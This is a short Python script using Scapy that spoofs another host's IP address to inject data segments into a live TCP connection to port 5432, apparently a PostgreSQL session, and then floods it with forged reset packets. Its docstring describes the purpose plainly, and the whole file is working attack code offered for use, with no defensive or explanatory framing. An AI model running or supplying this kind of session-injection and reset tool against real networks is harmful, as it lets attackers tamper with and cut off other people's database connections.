"""Puts data and then a reset into another's connection. Arguments: the gateway's address here, the source, the destination, port:seq:ack."""
import logging, sys
logging.getLogger("scapy").setLevel(logging.ERROR)
from scapy.all import IP, TCP, Ether, Raw, conf, get_if_hwaddr, getmacbyip, sendp
conf.verb = 0
here, src, dst, l = sys.argv[1:]; sport, seq, ack = (int(x) for x in l.split(":")); i = conf.route.route(here)[0]
e = Ether(dst=getmacbyip(here), src=get_if_hwaddr(i)) / IP(src=src, dst=dst)
for n in range(0, 40): sendp(e / TCP(sport=sport, dport=5432, flags="PA", seq=seq + n, ack=ack, window=500) / Raw(b"INJECTED\n"), iface=i)
for n in range(0, 200): sendp(e / TCP(sport=sport, dport=5432, flags="R", seq=seq + n), iface=i)
print("  40 segments and 200 resets with the right numbers sent from", i)
